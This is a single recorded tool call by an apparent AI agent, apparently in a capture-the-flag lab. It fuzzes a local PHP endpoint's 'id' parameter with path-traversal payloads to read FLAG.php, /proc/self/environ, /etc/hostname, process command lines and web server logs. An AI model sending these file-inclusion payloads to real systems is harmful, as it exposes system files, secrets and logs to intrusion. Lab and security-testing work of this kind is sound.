# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 FLAG.php 直接 include、环境变量与常见日志文件是否可由 LFI 读取","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":700,"max-requests":8,"query":{"id":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32969/post.php","variables":{"p":["../../../../FLAG.php","../../../FLAG.php","../../../../proc/self/environ","../../../../var/log/apache2/access.log","../../../../var/log/apache2/error.log","../../../../var/log/nginx/access.log","../../../../etc/hostname","../../../../proc/self/cmdline"]}},"identifier":"lfi_target_enum"}
```

